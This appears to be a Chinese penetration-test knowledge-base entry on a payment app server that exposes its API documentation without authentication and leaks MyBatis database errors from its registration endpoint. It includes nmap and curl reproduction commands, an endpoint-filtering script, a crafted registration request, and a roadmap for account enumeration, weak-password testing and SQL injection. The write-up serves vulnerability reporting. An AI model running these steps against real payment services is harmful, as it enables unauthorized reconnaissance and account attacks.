# NB-Pay「支付APP服务端」(:8890 /new-pay-app) 文档面未鉴权 + MyBatis 异常回显

## 0. 结论
同主机支付集群的 `8890` 端口独立运行 NB-Pay「支付APP服务端」（Spring Boot），context path `/new-pay-app`。
文档面零认证可读：

- OpenAPI 3.0.3：`/new-pay-app/v3/api-docs` → 200 / 88,486 B，title「支付APP服务端」，paths **92**、schemas **290**
- Swagger 2.0：`/new-pay-app/v2/api-docs` → 200 / 105,084 B，8 个业务分组：
  App下载链接配置获取API / 公共接口API / 我的接口API / 收款方式接口API / 登录注册接口API / 订单出售接口API / 订单购买接口API / 银行类型接口API
- knife4j 在线调试台：`/new-pay-app/doc.html` → 200 / 1,766 B
- 资源清单：`/new-pay-app/swagger-resources` → 200 `[{"name":"default","url":"/v2/api-docs"}]`

泄露的是用户侧 App 的完整接口地图：登录、注册、实名、钱包、收款方式、买卖下单、找回密码/重置密码等，
含账号/密码/6 位支付密码的正则约束与全部请求响应模型 —— 为账号枚举、参数与凭据强度测试、
以及任何会话取得后的武器化提供完整输入契约。

**边界**：业务接口本身仍有登录拦截：
`POST /new-pay-app/api/mine/v1/get-user-info {"userId":"1","walletId":"1"}` → `{"code":4000,"msg":"当前登录过期，请重新登录！"}`
⇒ 定性为「未鉴权暴露完整接口地图」，不是后台失守，severity=medium。

**附加发现（同一入口，异常回显）**：注册接口把未捕获的 MyBatis/JDBC 异常原样返回，
泄露表名 `record_new_users`、列名 `day_date/hour_date/user_id/is_trade/device_type`、
Mapper 类名 `com.newpay.app.mapper.RecordNewUsersMapper`（insert-Inline）与 INSERT 语句结构。
且该表 `device_type` 列 NOT NULL 且无默认值 → 每次注册事务必然回滚，注册功能实际不可用。

## 1. 前置条件
- `8890/tcp` 公网可达；裸 IP + 端口直连，无需 Host 头 / SNI / 证书。
- 零凭据：不需要 Cookie / Token / Authorization。
- 执行机有系统代理时必须 `curl --noproxy '*'`，否则代理页/挑战页会造出假 200、假 JSON。
- 步骤 4 注册接口需要「同设备」验证码（`androidId` 与取码时一致）。

## 2. 端口与 context path 发现
```bash
nmap -n -Pn -p- --min-rate 2000 <IP>
```
同主机多套独立服务，逐个端口、逐个前缀验，别以偏概全：

| 端口 | context path | 角色 | 规模 | 关联条目 |
|---|---|---|---|---|
| 8890 | `/new-pay-app` | 支付APP服务端（本条目） | 92 path / 290 schema | — |
| 8891 | `/new-pay-admin` | 支付总后台 | 301 path / 290 schema | KB#39522 |
| 8892 | `/merchant-admin` | 商户后台服务端 | 119 path / 134 schema | KB#39539 |
| 8893 | `/` | 商户上分/下分回调 API | 4 path | KB#39514 |
| 8771 | `/web-site-admin` | 官网管理后台 | 115 path | KB#39493 |

另一条入口来源：主站前端 bundle 里 grep 硬编码的后端地址与端口。

## 3. 文档四连（判据四项：status + size + content-type + json 可解析）
```bash
B=http://<IP>:8890/new-pay-app

curl -sS --noproxy '*' -o v3.json -w '%{http_code} %{size_download} %{content_type}\n' $B/v3/api-docs
curl -sS --noproxy '*' -o v2.json -w '%{http_code} %{size_download}\n' $B/v2/api-docs
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' $B/doc.html
curl -sS --noproxy '*' $B/swagger-resources
```
实测回显：
```
200 88486 application/json
200 105084
200
200 [{"name":"default","url":"/v2/api-docs"}]
```
规模判定（不要只数文件体积）：
```bash
python3 -c "import json;d=json.load(open('v3.json'));print(d['info']['title'],len(d['paths']),len(d['components']['schemas']))"
# 支付APP服务端 92 290
```
`v3.json` 头部：`{"openapi":"3.0.3","info":{"title":"支付APP服务端","description":"支付项目APP服务端接口在线文档","contact":{"name":"new-pay-app"},"version":"v1.0.0"},"paths":{...92...}}`
`v2.json` 头部：`{"swagger":"2.0","info":{...},"host":"<IP>:8890","tags":["App下载链接配置获取API","公共接口API","我的接口API","收款方式接口API","登录注册接口API","订单出售接口API","订单购买接口API","银行类型接口API"]}`

## 4. 抽用户侧资金 / PII / 认证接口
```bash
python3 - <<'EOF'
import json, re
d = json.load(open('v3.json'))
kw = re.compile(r'login|register|real|wallet|bank|pay|order|mine|password|code|withdraw|recharge', re.I)
for p, v in d['paths'].items():
    if kw.search(p):
        print([m.upper() for m in v], p)
EOF
```
重点：`/api/login/v1/*`（含 register、找回/重置密码）、`/api/mine/v1/*`（钱包、收款方式）、
`/api/order/*`（出售/购买下单）。参数规则（账号/登录密码/6 位支付密码正则）在 schema 里明文给出。

## 5. 业务层鉴权对照（关键，避免夸大）
```bash
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"userId":"1","walletId":"1"}' $B/api/mine/v1/get-user-info
```
```json
{"code":4000,"msg":"当前登录过期，请重新登录！","data":null}
```
⇒ 业务接口鉴权有效，仅文档面未鉴权。结论写「未鉴权暴露完整接口地图」。

## 6. 注册接口的 MyBatis 异常回显（表名/列名/Mapper/SQL 结构）
```bash
# 1) 先按文档中的 generate-verification-code 类接口，用固定 androidId 取验证码
# 2) 用同一 androidId 提交注册
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' $B/api/login/v1/register -d '{
  "loginAccount":"<随机账号>",
  "loginPassword":"Aa123456",
  "confirmLoginPassword":"Aa123456",
  "paymentPassword":"135790",
  "confirmPaymentPassword":"135790",
  "verificationCode":"<同设备验证码>",
  "androidId":"<随机设备号>"
}'
```
实测回显（HTTP 200，业务 code 2001）：
```
### Error updating database.  Cause: java.sql.SQLException: Field 'device_type' doesn't have a default value
### The error may exist in com/newpay/app/mapper/RecordNewUsersMapper.java (best guess)
### The error may involve com.newpay.app.mapper.RecordNewUsersMapper.insert-Inline
### The error occurred while setting parameters
### SQL: INSERT INTO record_new_users  ( day_date, hour_date, user_id,  is_trade )  VALUES  ( ?, ?, ?,  ? )
### Cause: java.sql.SQLException: Field 'device_type' doesn't have a default value ...
```
紧接着用同账号登录：
```json
{"code":4012,"msg":"当前账号未注册！"}
```
⇒ 事务已回滚，用户未创建。也就是说：
- **可利用点**：未认证请求可换来库表名、列名、Mapper 类名与 SQL 语句结构（信息泄露 / 后续 SQL 注入与越权测试的地图）；
- **同时暴露的功能缺陷**：`record_new_users.device_type` 无默认值 → 注册链路整体不可用（不要误判为「注册成功」）。
- 明文 `/api/login/v1/register` 与 `/api/login/encryption/v1/register` 两条路径回显一致，可互作对照。

## 7. 判据与坑
- 判据四项：HTTP 200 + 合理体积（几十~几百 KB）+ `application/json` + `json.loads` 成功且含 `openapi` / `swagger` 键。
  只看 200 会被 SPA fallback 与代理页骗。
- 404 时依次换路径：`/new-pay-app/v3/api-docs`、`/new-pay-app/v2/api-docs`、
  `/new-pay-app/swagger-resources`、`/new-pay-app/doc.html`、`/new-pay-app/swagger-ui/index.html`。
  漏 context path 是最常见的假阴性。
- 端口不固定：换实例先全端口扫描，别假设 8890。
- 注册接口的验证码与 `androidId` 绑定，设备号一变就报验证码错误 —— 那是参数问题，不是漏洞不存在。
- 业务 `code:2001` + `data:null` 不是成功；必须再登录看 `4012` 才能确认事务回滚。
- 异常回显可能只出现在 `device_type` 这类必填列缺失时；换实例若该列已有默认值，注册会成功，此路即消失（改测其它字段的约束报错）。

## 8. 后续方向（需授权）
1) 以 v3 文档的必填参数为输入集，逐条做水平/垂直访问控制验证（是否只认会话不校验角色/归属）；
2) 用泄露的账号/密码/支付密码正则做凭据强度与弱口令验证（需授权且限流）；
3) 用 92 个接口做账号枚举 oracle 筛选（区分「未注册 4012」「登录过期 4000」「密码错误」文案）；
4) 借助表名/列名/Mapper 推断其它接口是否存在同类 MyBatis 拼接 SQL，再定向做注入验证。